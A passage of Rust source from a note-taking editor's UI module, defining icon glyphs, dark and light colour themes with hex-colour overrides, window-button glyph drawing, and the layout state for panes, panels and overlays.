//! Lays out editor panes, panels and overlays into the GPU scene. [`Ui`] holds
//! the layout state, and [`Theme`] holds the colours.

use std::{
    collections::HashMap,
    ops::Range,
    sync::{Arc, OnceLock},
    time::{Duration, Instant},
};

use folio_app::{
    Beside, Command, Completion, Icon, InputBox, Menu, Numbers, Output, Overlay, Panel, Picker,
    PickerKind, Speller, View,
    check::Problem,
    folders,
    markdown::{self, Block, LABEL_COLORS, LineKind, Tone, Typeset, label_color},
    page::{Control, SettingsPage},
    talk::{Entry, Status, Talk},
    theme::Colours,
};
use folio_core::{Anchor, structure::Heading};
use folio_editor::{Editor, Keymap, Mode, Rope, Scroll, line_end, line_start};
use folio_typst::{Look, MathSyntax, Outcome, Picture, Piece, Renderer};
use glyphon::{
    Attrs, AttrsList, AttrsOwned, Buffer, BufferLine, Cursor, Family, FontSystem, Metrics, Shaping,
    Style, Weight, Wrap,
    cosmic_text::{Hinting, LineEnding},
};

use crate::{
    scene::{Image, Layer, Quad, Rgba, Scene, TextBlock},
    web,
};

mod terminal;

/// Bundled monospace family, in every weight and in italic. System fonts supply
/// characters that it lacks.
pub const FONT_FAMILY: &str = betamax_fonts::JETBRAINS_MONO_FAMILY;

/// Width of one character of the bundled font, as a fraction of its size.
const ADVANCE_EM: f32 = 0.6;

static ICONS: OnceLock<Option<String>> = OnceLock::new();

/// Returns the font family for icons, with cell-width Nerd Fonts and
/// symbol-only faces first.
fn icon_family(fonts: &FontSystem) -> Option<String> {
    if cfg!(test) {
        return None;
    }
    let faces = fonts.db().faces();
    let mut found: Vec<&str> = faces
        .flat_map(|face| face.families.iter().map(|(name, _)| name.as_str()))
        .filter(|name| name.contains("Nerd Font"))
        .collect();
    found.sort_by_key(|name| {
        (
            !name.ends_with("Nerd Font Mono"),
            !name.starts_with("Symbols"),
            name.len(),
        )
    });
    found.first().map(|name| (*name).to_owned())
}

fn icon_font() -> Option<&'static str> {
    ICONS.get().and_then(|family| family.as_deref())
}

/// Returns true if `c` is in a Unicode private-use range, where Nerd Font
/// glyphs are.
fn is_icon(c: char) -> bool {
    matches!(c as u32, 0xE000..=0xF8FF | 0xF0000..=0xFFFFD)
}

fn glyph(icon: Icon) -> &'static str {
    match icon {
        Icon::None => "",
        Icon::Note => "\u{f0f6}",
        Icon::Folder => "\u{f07b}",
        Icon::FolderOpen => "\u{f07c}",
        Icon::Search => "\u{f002}",
        Icon::Heading => "\u{f1dc}",
        Icon::Link => "\u{f0c1}",
        Icon::Back => "\u{f060}",
        Icon::Forward => "\u{f061}",
        Icon::Calendar => "\u{f073}",
        Icon::Inbox => "\u{f01c}",
        Icon::Check => "\u{f046}",
        Icon::Panel => "\u{f0db}",
        Icon::Vault => "\u{f1c0}",
        Icon::Close => "\u{f00d}",
        Icon::Eraser => "\u{f12d}",
        Icon::Book => "\u{f02d}",
        Icon::List => "\u{f03a}",
        Icon::Gear => "\u{f013}",
        Icon::Agent => "\u{f086}",
        Icon::Hide => "\u{f070}",
        Icon::Stop => "\u{f04d}",
        Icon::Undo => "\u{f0e2}",
        Icon::Model => "\u{f2db}",
        Icon::Options => "\u{f1de}",
        Icon::New => "\u{f067}",
        Icon::Move => "\u{f047}",
        Icon::Rename => "\u{f040}",
        Icon::Tag => "\u{f02b}",
        Icon::History => "\u{f1da}",
        Icon::Trash => "\u{f1f8}",
        Icon::Play => "\u{f04b}",
        Icon::PlayAll => "\u{f050}",
        Icon::Keep => "\u{f0c7}",
        Icon::Problem => "\u{f071}",
        Icon::Toggle => "\u{f205}",
        Icon::Markdown => "\u{f1c9}",
        Icon::Eye => "\u{f06e}",
        Icon::Numbers => "\u{f0cb}",
        Icon::Spell => "\u{f031}",
        Icon::Suggest => "\u{f0eb}",
        Icon::Code => "\u{f121}",
        Icon::Magic => "\u{f0d0}",
        Icon::Open => "\u{f08e}",
        Icon::Scroll => "\u{f07d}",
        Icon::Window => "\u{f2d0}",
        Icon::Next => "\u{f054}",
        Icon::Previous => "\u{f053}",
        Icon::Save => "\u{f0c7}",
        Icon::Quit => "\u{f08b}",
        Icon::Tabs => "\u{f24d}",
        Icon::Theme => "\u{f1fc}",
        Icon::Font => "\u{f031}",
        Icon::Size => "\u{f034}",
        Icon::Terminal => "\u{f120}",
        Icon::Clock => "\u{f017}",
        Icon::Menu => "\u{f0c9}",
        Icon::Sync => "\u{f021}",
        Icon::Key => "\u{f084}",
    }
}

fn iconed(icon: Icon) -> String {
    match (icon_font(), glyph(icon)) {
        (Some(_), picture) if !picture.is_empty() => format!("{picture} "),
        _ => String::new(),
    }
}

/// Returns the font size that snaps the character advance to whole pixels, for
/// sharp glyphs.
fn snapped(px: f32, advance_em: f32) -> f32 {
    (px * advance_em).round().max(1.0) / advance_em
}

/// Maximum wrapped line width in characters.
const MAX_COLUMNS: f32 = 88.0;

/// Pane width, in pixels, below which the inactive pane is hidden.
const NARROWEST_PANE: f32 = 240.0;

#[derive(Debug, Clone, Copy)]
struct Typing {
    x: f32,
    y: f32,
    tall: f32,
    font_px: f32,
}

/// Invisible placeholder with the UTF-8 byte length of a nonbreaking space.
const ROOM: char = '\u{b5}';

/// Size at which math is typeset, in points. Only its ratio to the pixels of
/// the frame matters.
const MATH_PT: f32 = 11.0;

/// Size of math relative to the font of the text around it.
const MATH_SCALE: f32 = 1.15;

pub struct Theme {
    pub background: Rgba,
    pub text: Rgba,
    pub dim: Rgba,
    pub heading: Rgba,
    pub accent: Rgba,
    pub code: Rgba,
    pub code_background: Rgba,
    pub quote: Rgba,
    pub rule: Rgba,
    pub warning: Rgba,
    pub error: Rgba,
    pub keyword: Rgba,
    pub name: Rgba,
    pub call: Rgba,
    pub number: Rgba,
    pub comment: Rgba,
    pub cursor: Rgba,
    pub selection: Rgba,
    pub search_match: Rgba,
    pub current_line: Rgba,
    pub status_background: Rgba,
    pub status_text: Rgba,
    pub panel: Rgba,
    pub panel_border: Rgba,
    pub panel_selected: Rgba,
    pub mode_normal: Rgba,
    pub mode_insert: Rgba,
    pub mode_visual: Rgba,
    pub paper: Rgba,
    pub misspelled: Rgba,
    /// Text and background for each label colour.
    pub labels: [(Rgba, Rgba); LABEL_COLORS as usize],
}

impl Theme {
    pub fn dark() -> Self {
        Theme {
            background: Rgba::rgb(24, 25, 28),
            text: Rgba::rgb(212, 212, 206),
            dim: Rgba::rgb(118, 122, 130),
            heading: Rgba::rgb(236, 224, 196),
            accent: Rgba::rgb(126, 178, 250),
            code: Rgba::rgb(156, 198, 134),
            code_background: Rgba::rgb(31, 33, 38),
            quote: Rgba::rgb(160, 164, 176),
            rule: Rgba::rgb(58, 61, 70),
            warning: Rgba::rgb(232, 170, 110),
            error: Rgba::rgb(242, 92, 92),
            keyword: Rgba::rgb(198, 150, 232),
            name: Rgba::rgb(128, 214, 208),
            call: Rgba::rgb(126, 178, 250),
            number: Rgba::rgb(240, 190, 120),
            comment: Rgba::rgb(118, 122, 130),
            // Use solid colours: blends in linear light make a faint white
            // overlay far too bright.
            cursor: Rgba::rgb(88, 96, 114),
            selection: Rgba::rgb(46, 62, 92),
            search_match: Rgba::rgb(92, 76, 36),
            current_line: Rgba::rgb(30, 31, 35),
            status_background: Rgba::rgb(32, 34, 39),
            status_text: Rgba::rgb(158, 162, 170),
            panel: Rgba::rgb(36, 38, 44),
            panel_border: Rgba::rgb(62, 66, 76),
            panel_selected: Rgba::rgb(52, 60, 78),
            mode_normal: Rgba::rgb(126, 178, 250),
            mode_insert: Rgba::rgb(156, 198, 134),
            mode_visual: Rgba::rgb(198, 150, 232),
            paper: Rgba::rgb(236, 236, 232),
            misspelled: Rgba::rgb(226, 104, 104),
            labels: [
                (Rgba::rgb(142, 190, 255), Rgba::rgb(36, 52, 80)),
                (Rgba::rgb(166, 212, 144), Rgba::rgb(40, 58, 40)),
                (Rgba::rgb(240, 190, 120), Rgba::rgb(74, 54, 28)),
                (Rgba::rgb(214, 164, 242), Rgba::rgb(60, 42, 78)),
                (Rgba::rgb(240, 150, 150), Rgba::rgb(78, 38, 40)),
                (Rgba::rgb(128, 214, 208), Rgba::rgb(30, 62, 62)),
            ],
        }
    }

    /// Returns the colours for a light theme: dark text on pale paper.
    pub fn light() -> Self {
        Theme {
            background: Rgba::rgb(250, 249, 246),
            text: Rgba::rgb(40, 42, 46),
            dim: Rgba::rgb(108, 112, 120),
            heading: Rgba::rgb(24, 52, 100),
            accent: Rgba::rgb(36, 96, 200),
            code: Rgba::rgb(28, 116, 60),
            code_background: Rgba::rgb(238, 237, 232),
            quote: Rgba::rgb(92, 96, 106),
            rule: Rgba::rgb(210, 209, 203),
            warning: Rgba::rgb(176, 98, 16),
            error: Rgba::rgb(204, 44, 44),
            keyword: Rgba::rgb(130, 60, 172),
            name: Rgba::rgb(0, 118, 120),
            call: Rgba::rgb(30, 90, 190),
            number: Rgba::rgb(166, 98, 0),
            comment: Rgba::rgb(108, 112, 120),
            cursor: Rgba::rgb(172, 184, 206),
            selection: Rgba::rgb(192, 212, 246),
            search_match: Rgba::rgb(250, 226, 140),
            current_line: Rgba::rgb(242, 241, 236),
            status_background: Rgba::rgb(236, 235, 230),
            status_text: Rgba::rgb(78, 82, 90),
            panel: Rgba::rgb(226, 225, 220),
            panel_border: Rgba::rgb(198, 197, 191),
            panel_selected: Rgba::rgb(204, 216, 238),
            mode_normal: Rgba::rgb(36, 96, 200),
            mode_insert: Rgba::rgb(28, 128, 68),
            mode_visual: Rgba::rgb(140, 68, 182),
            paper: Rgba::rgb(255, 255, 255),
            misspelled: Rgba::rgb(212, 60, 60),
            labels: [
                (Rgba::rgb(28, 78, 170), Rgba::rgb(214, 228, 250)),
                (Rgba::rgb(36, 108, 48), Rgba::rgb(216, 238, 212)),
                (Rgba::rgb(148, 88, 8), Rgba::rgb(250, 232, 198)),
                (Rgba::rgb(118, 58, 160), Rgba::rgb(236, 222, 246)),
                (Rgba::rgb(170, 48, 48), Rgba::rgb(250, 222, 222)),
                (Rgba::rgb(16, 108, 104), Rgba::rgb(208, 238, 234)),
            ],
        }
    }

    /// Returns the theme of a vault: the `dark` or `light` set, with the vault
    /// colours in place of the defaults. Skips a value that is not a valid
    /// colour.
    pub fn of(colours: &Colours) -> Self {
        let mut theme = match colours.light {
            true => Theme::light(),
            false => Theme::dark(),
        };
        for (name, written) in &colours.set {
            let Some(colour) = colour(written) else {
                continue;
            };
            let place = match name.as_str() {
                "background" => &mut theme.background,
                "text" => &mut theme.text,
                "dim" => &mut theme.dim,
                "heading" => &mut theme.heading,
                "accent" => &mut theme.accent,
                "code" => &mut theme.code,
                "code_background" => &mut theme.code_background,
                "quote" => &mut theme.quote,
                "rule" => &mut theme.rule,
                "warning" => &mut theme.warning,
                "error" => &mut theme.error,
                "keyword" => &mut theme.keyword,
                "name" => &mut theme.name,
                "call" => &mut theme.call,
                "number" => &mut theme.number,
                "comment" => &mut theme.comment,
                "cursor" => &mut theme.cursor,
                "selection" => &mut theme.selection,
                "search_match" => &mut theme.search_match,
                "current_line" => &mut theme.current_line,
                "status_background" => &mut theme.status_background,
                "status_text" => &mut theme.status_text,
                "panel" => &mut theme.panel,
                "panel_border" => &mut theme.panel_border,
                "panel_selected" => &mut theme.panel_selected,
                "mode_normal" => &mut theme.mode_normal,
                "mode_insert" => &mut theme.mode_insert,
                "mode_visual" => &mut theme.mode_visual,
                "misspelled" => &mut theme.misspelled,
                _ => continue,
            };
            *place = colour;
        }
        if !colours.set.is_empty() {
            let hues = [
                theme.accent,
                theme.code,
                theme.number,
                theme.keyword,
                theme.error,
                theme.name,
            ];
            for (label, hue) in theme.labels.iter_mut().zip(hues) {
                *label = (hue, mixed(hue, theme.background, 0.8));
            }
            theme.paper = match colours.light {
                true => Rgba::rgb(255, 255, 255),
                false => Rgba::rgb(236, 236, 232),
            };
        }
        theme
    }

    fn tone(&self, tone: Tone) -> Rgba {
        match tone {
            Tone::Text => self.text,
            Tone::Dim | Tone::Done => self.dim,
            Tone::Heading => self.heading,
            Tone::Marker | Tone::Link => self.accent,
            Tone::Code => self.code,
            Tone::Quote => self.quote,
            Tone::Keyword => self.keyword,
            Tone::Name => self.name,
            Tone::Call => self.call,
            Tone::Number => self.number,
            Tone::Comment => self.comment,
            Tone::Label(color) => self.labels[color as usize % self.labels.len()].0,
        }
    }
}

fn mixed(from: Rgba, to: Rgba, way: f32) -> Rgba {
    let part = |from: u8, to: u8| (from as f32 + (to as f32 - from as f32) * way).round() as u8;
    Rgba::rgb(part(from.0, to.0), part(from.1, to.1), part(from.2, to.2))
}

/// Parses a theme colour: `#rrggbb` or `#rgb`.
fn colour(written: &str) -> Option<Rgba> {
    let digits = written.trim().strip_prefix('#')?;
    let part = |from: usize, len: usize| {
        let part = digits.get(from..from + len)?;
        let value = u8::from_str_radix(part, 16).ok()?;
        // One digit stands for itself twice: `c` is `cc`.
        Some(if len == 1 { value * 17 } else { value })
    };
    match digits.len() {
        6 => Some(Rgba::rgb(part(0, 2)?, part(2, 2)?, part(4, 2)?)),
        3 => Some(Rgba::rgb(part(0, 1)?, part(1, 1)?, part(2, 1)?)),
        _ => None,
    }
}

struct Said {
    /// Layout inputs: the amount of text, the room and the picture count.
    key: (u64, u32, u32, u64),
    buffer: Buffer,
    tall: f32,
    /// Items drawn behind each line.
    marks: Vec<Mark>,
    /// Typeset pieces: the line, the line bytes left for the piece or `None`
    /// for a whole line, and the picture.
    pictures: Vec<(usize, Option<Range<usize>>, Arc<Picture>)>,
    placed: Placed,
}

/// A laid-out page of a Typst preview: page number, top-left window position,
/// pixels per point and visible area.
#[derive(Debug, Clone, Copy, PartialEq)]
struct PagePlace {
    page: usize,
    x: f32,
    y: f32,
    pixels_per_pt: f32,
    seen: Rect,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Mark {
    None,
    Code,
    Rule,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Target {
    Text(usize),
    /// Task checkbox on the line that contains this position.
    Checkbox(usize),
    OtherPane,
    /// Point on a Typst preview page: zero-based page number, and x and y in
    /// thousandths of a point.
    Page(usize, i32, i32),
    /// A heading in the side panel, by its line.
    Heading(usize),
    Note(String),
    Folder(String),
    Agent,
    AgentChoice(usize),
    Terminal,
    Label(String),
    Command(Command),
    Menu,
    Tab(usize),
    Row(usize),
    /// Button on a list row: row index and button index.
    RowButton(usize, usize),
    MenuEntry(usize),
    /// Inactive area of a list or menu. A click there is not a click away.
    Inside,
    Setting(usize),
    /// Control part of a settings row: row index and part index.
    SettingPart(usize, usize),
    Window(Frame),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Frame {
    Minimize,
    Maximize,
    Close,
    Drag,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct Chrome {
    pub maximized: bool,
    pub fullscreen: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
enum FrameGlyph {
    Minimize,
    Maximize,
    Restore,
    Close,
    Gear,
}

/// Returns the icon of a window button, `size` pixels square, with lines
/// `stroke` pixels wide.
fn frame_glyph(glyph: FrameGlyph, size: u32, stroke: u32, ink: Rgba) -> Picture {
    let (whole, thick) = (size as f32, stroke as f32);
    let outline = |x: f32, y: f32, [left, top, right, bottom]: [f32; 4]| {
        let within = x >= left && x < right && y >= top && y < bottom;
        let hollow =
            x >= left + thick && x < right - thick && y >= top + thick && y < bottom - thick;
        within && !hollow
    };
    let drawn = |x: f32, y: f32| match glyph {
        FrameGlyph::Minimize => {
            let middle = (whole / 2.0).floor();
            y >= middle && y < middle + thick
        }
        FrameGlyph::Maximize => outline(x, y, [0.0, 0.0, whole, whole]),
        FrameGlyph::Restore => {
            let off = (whole * 0.2).round().max(thick + 1.0);
            let front = [0.0, off, whole - off, whole];
            let back = [off, 0.0, whole, whole - off];
            let hidden = x >= front[0] && x < front[2] && y >= front[1] && y < front[3];
            outline(x, y, front) || (outline(x, y, back) && !hidden)
        }
        FrameGlyph::Close => {
            let half = thick * 0.85;
            (x - y).abs() <= half || (x + y - whole).abs() <= half
        }
        FrameGlyph::Gear => {
            // A gear: a ring with a centre hole and eight teeth, each tooth as
            // wide as the gap beside it.
            let (across, down) = (x - whole / 2.0, y - whole / 2.0);
            let out = (across * across + down * down).sqrt();
            let turn = down.atan2(across) / std::f32::consts::TAU * 8.0;
            let tooth = (turn - turn.floor() - 0.5).abs() < 0.25;
            let rim = match tooth {
                true => whole * 0.5,
                false => whole * 0.37,
            };
            out <= rim && out >= whole * 0.17
        }
    };
    // Pixel opacity equals the fraction of the pixel that the mark covers.
    const SAMPLES: u32 = 4;
    let mut rgba = Vec::with_capacity((size * size * 4) as usize);
    for row in 0..size {
        for column in 0..size {
            let mut covered = 0;
            for down in 0..SAMPLES {
                for across in 0..SAMPLES {
                    let x = column as f32 + (across as f32 + 0.5) / SAMPLES as f32;
                    let y = row as f32 + (down as f32 + 0.5) / SAMPLES as f32;
                    covered += u32::from(drawn(x, y));
                }
            }
            let alpha = (covered * 255 / (SAMPLES * SAMPLES)) as u8;
            rgba.extend([ink.0, ink.1, ink.2, alpha]);
        }
    }
    Picture {
        width: size,
        height: size,
        rgba,
        baseline: None,
    }
}

fn round_quad(quads: &mut Vec<Quad>, rounds: &mut Vec<(usize, f32)>, quad: Quad, radius: f32) {
    rounds.push((quads.len(), radius));
    quads.push(quad);
}

fn meet(one: Rect, other: Rect) -> Rect {
    [
        one[0].max(other[0]),
        one[1].max(other[1]),
        one[2].min(other[2]),
        one[3].min(other[3]),
    ]
}

/// Returns the part of `rect` inside `within` as a quad with a placeholder
/// colour, or `None` if empty.
fn clipped_quad(rect: Rect, within: Rect) -> Option<Quad> {
    let [left, top, right, bottom] = meet(rect, within);
    (right > left && bottom > top).then_some(Quad {
        x: left,
        y: top,
        w: right - left,
        h: bottom - top,
        color: Rgba::rgb(0, 0, 0),
    })
}

/// A rectangle on screen: left, top, right, bottom.
type Rect = [f32; 4];

/// A body row: its display form and its layout line.
type Row = (markdown::Line, BufferLine);

enum SideRow {
    /// Section header: name and item count.
    Header(&'static str, usize),
    Item {
        text: String,
        color: Rgba,
        target: Option<Target>,
        /// True for the current item: the shown note, or the heading of the
        /// cursor section.
        current: bool,
        /// Background colour of the text, as on a label.
        chip: Option<Rgba>,
    },
    Gap,
}

/// Inputs of the last `body` build. If none changes, the laid-out text is
/// reused.
#[derive(PartialEq)]
struct BodyKey {
    path: String,
    revision: u64,
    top_line: usize,
    rows: usize,
    width: u32,
    scale: u32,
    rendered: bool,
    /// Cursor offset in its line, if the line can contain math or a picture
    /// that the cursor can enter.
    inline: Option<usize>,
    /// Horizontal start of the text in the window. Items beside the text move
    /// with it.
    left: u32,
    cursor_line: usize,
    math: MathSyntax,
    numbers: Numbers,
    /// Picture count at build time. A new picture can belong in the text.
    pictures: u64,
    /// Version of the code output used for this build.
    outputs: u64,
    /// Version of the page height reports used for this build.
    pages: u64,
}

/// Space under an edited piece for its picture. While the cursor is in the
/// piece, the piece shows as written.
struct Room {
    /// Body row of the room, which is not a line of the note.
    row: usize,
    picture: Option<Arc<Picture>>,
    /// Laid-out reason why there is no picture, and its position.
    message: Option<(Buffer, Placed)>,
    /// True to centre math that is alone on its line.
    centred: bool,
}

/// Position and clip of a piece of overlay text.
struct Placed {
    x: f32,
    y: f32,
    clip: [f32; 4],
}

/// A note as one pane shows it: view position, laid-out text and window
/// position. A window has one pane, or two side by side.
struct Pane {
    /// Horizontal extent of the pane: all of the note area, or half of it.
    left: f32,
    right: f32,
    /// First document line on screen, for the shown tab.
    top_line: usize,
    /// Part of that line above the text top, in pixels, for the note in
    /// `lift_of`. The view does not move by whole lines, because a picture line
    /// is tall.
    lift: f32,
    lift_of: String,
    /// Distance that the wheel still moves the view, in pixels down.
    wheel: f32,
    /// Cursor and revision at the last manual scroll. A change to either makes
    /// the view follow the cursor again.
    adrift: Option<(usize, u64)>,
    /// Revision and anchor of the inactive pane's first visible line.
    held: Option<(u64, Anchor)>,
    body: Buffer,
    body_key: Option<BodyKey>,
    /// Display form of each line in `body`, in the same order.
    lines: Vec<markdown::Line>,
    /// Block state at `top_line`, so a scroll in a long note does not reread
    /// the text above.
    block_at_top: Option<(String, u64, usize, Block)>,
    /// Character under the cursor, laid out again in the text colour. Under a
    /// block cursor, a dim character is not readable.
    cursor_glyph: Option<(Buffer, Placed)>,
    /// Laid-out line numbers on screen, each with its offset down from the text
    /// top and left of the text edge.
    gutter: Vec<(Buffer, f32, f32)>,
    /// Math syntax of the shown note. `folder` is the folder of the note in the
    /// vault.
    math: MathSyntax,
    folder: String,
    /// Space under the piece at the cursor, for its picture.
    room: Option<Room>,
    /// Body rows that are not note lines, in order: the room and code output
    /// that is not in the note.
    extras: Vec<usize>,
    /// Rows among `extras` that hold pages of output: row, page path in the
    /// vault, and the run that made it.
    pages: Vec<(usize, String, u64)>,
    /// Pane side: the left or only pane, or the right pane.
    side: usize,
    /// Old preview to keep during a render, keyed by note, start line and
    /// source offset.
    last_preview: Option<((String, usize, usize), Arc<Picture>)>,
    /// Horizontal start of the text in the window, and the text width.
    body_left: f32,
    text_width: f32,
}

impl Pane {
    fn new(fonts: &mut FontSystem) -> Self {
        Pane {
            left: 0.0,
            right: 0.0,
            top_line: 0,
            lift: 0.0,
            lift_of: String::new(),
            wheel: 0.0,
            adrift: None,
            held: None,
            body: Buffer::new(fonts, Metrics::new(15.0, 23.0)),
            body_key: None,
            lines: Vec::new(),
            block_at_top: None,
            cursor_glyph: None,
            gutter: Vec::new(),
            math: MathSyntax::Latex,
            folder: String::new(),
            room: None,
            extras: Vec::new(),
            pages: Vec::new(),
            side: 0,
            last_preview: None,
            body_left: 0.0,
            text_width: 0.0,
        }
    }

    /// Clears the cached state of a vault that is no longer shown.
    fn forget(&mut self) {
        self.body_key = None;
        self.block_at_top = None;
        self.last_preview = None;
        self.room = None;
        self.held = None;
        self.lift_of.clear();
        (self.top_line, self.lift, self.wheel, self.adrift) = (0, 0.0, 0.0, None);
    }
}

pub struct Ui {
    theme: Theme,
    /// Vault colours from which `theme` is made.
    colours: Colours,
    scale: f32,
    width: f32,
    height: f32,
    /// The pane with the keys: the only pane, unless the window is split.
    /// During layout it is the pane in progress, and the two panes swap for the
    /// turn of the other.
    pane: Pane,
    /// The pane without the keys, if the window is split and has room for both.
    other: Option<Pane>,
    /// True if the pane with the keys was on the right at the last layout, if
    /// there were two panes.
    keys_right: Option<bool>,
    /// True if frames come in sequence, so the view can move smoothly. A single
    /// drawn frame has no next frame.
    animated: bool,
    /// True if the view has more distance to move and needs another frame.
    gliding: bool,
    /// Time of the last layout.
    last_frame: Option<Instant>,
    tabs: Buffer,
    status_left: Buffer,
    status_right: Buffer,
    side: Buffer,
    /// Buttons along the top of the side panel.
    side_tools: Buffer,
    /// Scroll offset of the side panel, in pixels down, and the height of its
    /// content.
    side_scroll: f32,
    side_content: f32,
    /// Vertical position where the side panel list starts.
    side_list_top: f32,
    /// Click targets outside the note text: tabs, buttons and side panel rows.
    /// Later targets are on top.
    chrome_targets: Vec<(Rect, Target)>,
    /// Click targets on the open menu or list, and its frame. A click inside
    /// the frame is not a click away.
    overlay_targets: Vec<(Rect, Target)>,
    overlay_frame: Option<Rect>,
    /// True if the open menu or list receives all clicks. False for the
    /// settings page, because the area around it accepts clicks.
    overlay_modal: bool,
    /// Title bar state when the window draws its own bar: window state,
    /// buttons, drag bar and button icons.
    chrome: Option<Chrome>,
    window_targets: Vec<(Rect, Target)>,
    title_bar: Option<Rect>,
    frame_glyphs: HashMap<(FrameGlyph, u32, Rgba), Arc<Picture>>,
    /// Horizontal start of the tabs and their right limit.
    tabs_x: f32,
    tabs_right: f32,
    /// Scroll offset of the settings page, in pixels down.
    page_scroll: f32,
    /// First visible row of the open list.
    list_first: usize,
    /// Widths of characters that the note font lacks, as a fraction of the font
    /// size. `wides_font` is the font for these widths.
    wides: HashMap<char, f32>,
    wides_font: String,
    /// Input method composition text, not yet typed, shown at its future
    /// position.
    preedit: String,
    /// Window position of typed text, as of the last layout.
    typing_at: Option<Typing>,
    ime_quads: Vec<Quad>,
    ime_text: Vec<(Buffer, Placed)>,
    /// Pointer position, for the hover state.
    pointer: (f32, f32),
    /// Note font family and text size before display scale. `advance_em` is the
    /// space width as a fraction of the size.
    font: String,
    font_size: f32,
    advance_em: f32,
    quads: Vec<Quad>,
    /// Note rectangles drawn above the selection, so it does not hide the task
    /// boxes.
    late_quads: Vec<Quad>,
    /// Round-corner entries for `quads`: see [`Layer::rounds`]. Each of the
    /// three rectangle lists has such a list.
    rounds: Vec<(usize, f32)>,
    float_rounds: Vec<(usize, f32)>,
    overlay_rounds: Vec<(usize, f32)>,
    /// Typeset pieces of the note, and pages of a preview.
    images: Vec<Image>,
    /// Icons on the window buttons and the settings gear, drawn over their
    /// bars.
    chrome_images: Vec<Image>,
    /// Rectangles, images and positioned text of the menu or picker.
    overlay_quads: Vec<Quad>,
    overlay_images: Vec<Image>,
    overlay_text: Vec<(Buffer, Placed)>,
    /// View change that a command requests, for the pane with the keys at the
    /// next layout. `pending_lines` is a requested scroll in pixels down.
    pending_scroll: Option<Scroll>,
    pending_lines: f32,
    numbers: Numbers,
    /// Word count of the note, with the note path and revision counted.
    counted: Option<(String, u64, usize)>,
    running: Option<String>,
    renderer: Renderer,
    /// Ascent and descent of body text, and the font size of the measure.
    edges: Option<(f32, f32, f32)>,
    /// Agent panel: horizontal position, width, scroll offset back in the
    /// conversation, and text.
    agent_left: f32,
    agent_width: f32,
    agent_scroll: f32,
    agent_text: Vec<(Buffer, Placed)>,
    /// Laid-out conversation, kept between frames and rebuilt only when the
    /// conversation or its room changes.
    agent_said: Option<Said>,
    terminal: terminal::Pane,
    /// Reported height of each page of output, in page pixels, keyed by page
    /// and pane.
    page_heights: HashMap<(String, usize), f32>,
    pages_version: u64,
    pages: web::Frame,
    in_output: bool,
    /// Items above the note: the picture of the edited piece and preview
    /// messages.
    float_quads: Vec<Quad>,
    float_images: Vec<Image>,
    float_text: Vec<(Buffer, Placed)>,
    /// Scroll offset of the Typst preview. The last picture of each page stays
    /// visible until a newer one exists.
    preview_scroll: f32,
    preview_path: String,
    preview_followed: Option<(usize, i32)>,
    preview_pages: HashMap<usize, Arc<Picture>>,
    /// Last layout position of each preview page, for hit tests.
    preview_places: Vec<PagePlace>,
    /// Cursor position set by a click on a page. While the cursor stays there,
    /// the pages do not follow it.
    preview_held: Option<usize>,
    // Geometry from the last layout, for hit tests and scrolls.
    preview_left: f32,
    preview_width: f32,
    tab_bar_height: f32,
    side_width: f32,
    body_top: f32,
    body_height: f32,
    status_left_x: f32,
    status_right_x: f32,
    status_text_y: f32,
}

impl Ui {
    pub fn new(
        fonts: &mut FontSystem,
        renderer: Renderer,
        width: u32,
        height: u32,
        scale: f32,
    ) -> Self {
        ICONS.get_or_init(|| icon_family(fonts));
        let small = Metrics::new(13.0, 18.0);
        let mut ui = Ui {
            theme: Theme::dark(),
            colours: Colours::default(),
            scale,
            width: width as f32,
            height: height as f32,
            pane: Pane::new(fonts),
            other: None,
            keys_right: None,
            animated: false,
            gliding: false,
            last_frame: None,
            tabs: Buffer::new(fonts, small),
            status_left: Buffer::new(fonts, small),
            status_right: Buffer::new(fonts, small),
            side: Buffer::new(fonts, small),
            side_tools: Buffer::new(fonts, small),
            side_scroll: 0.0,
            side_content: 0.0,
            side_list_top: 0.0,
            chrome_targets: Vec::new(),
            overlay_targets: Vec::new(),
            overlay_frame: None,
            overlay_modal: true,
            chrome: None,
            window_targets: Vec::new(),
            title_bar: None,
            frame_glyphs: HashMap::new(),
            tabs_x: 0.0,
            tabs_right: 0.0,
            page_scroll: 0.0,
            list_first: 0,
            wides: HashMap::new(),
            wides_font: String::new(),
            preedit: String::new(),
            typing_at: None,
            ime_quads: Vec::new(),
            ime_text: Vec::new(),
            pointer: (-1.0, -1.0),
            font: FONT_FAMILY.to_owned(),
            font_size: 15.0,
            advance_em: ADVANCE_EM,
            quads: Vec::new(),
            late_quads: Vec::new(),
            rounds: Vec::new(),
            float_rounds: Vec::new(),
            overlay_rounds: Vec::new(),
            images: Vec::new(),
            chrome_images: Vec::new(),
            overlay_quads: Vec::new(),
            overlay_images: Vec::new(),
            overlay_text: Vec::new(),
            pending_scroll: None,
            pending_lines: 0.0,
            numbers: Numbers::Off,
            counted: None,
            running: None,
            renderer,
            edges: None,
            agent_left: 0.0,
            agent_width: 0.0,
            agent_scroll: 0.0,
            agent_text: Vec::new(),
            agent_said: None,
            terminal: terminal::Pane::default(),
            page_heights: HashMap::new(),
            pages_version: 0,
            pages: web::Frame::default(),
            in_output: false,
            float_quads: Vec::new(),
            float_images: Vec::new(),
            float_text: Vec::new(),
            preview_scroll: 0.0,
            preview_path: String::new(),
            preview_followed: None,
            preview_pages: HashMap::new(),
            preview_places: Vec::new(),
            preview_held: None,
            preview_left: 0.0,
            preview_width: 0.0,
            tab_bar_height: 0.0,
            side_width: 0.0,
            body_top: 0.0,
            body_height: 0.0,
            status_left_x: 0.0,
            status_right_x: 0.0,
            status_text_y: 0.0,
        };
        ui.resize(width, height, scale);
        ui
    }

    pub fn resize(&mut self, width: u32, height: u32, scale: f32) {
        self.width = width.max(1) as f32;
        self.height = height.max(1) as f32;
        self.scale = scale;
        self.stale();
    }

    fn stale(&mut self) {
        self.pane.body_key = None;
        if let Some(other) = &mut self.other {
            other.body_key = None;
        }
    }

    /// Returns true if the background is light. A light theme uses another
    /// surface format: see `gfx::target_format`.
    pub fn is_light(&self) -> bool {
        let Rgba(red, green, blue, _) = self.theme.background;
        (red as u32 * 299 + green as u32 * 587 + blue as u32 * 114) / 1000 > 140
    }

    pub fn set_chrome(&mut self, chrome: Option<Chrome>) {
        if self.chrome.is_some() != chrome.is_some() {
            self.stale();
        }
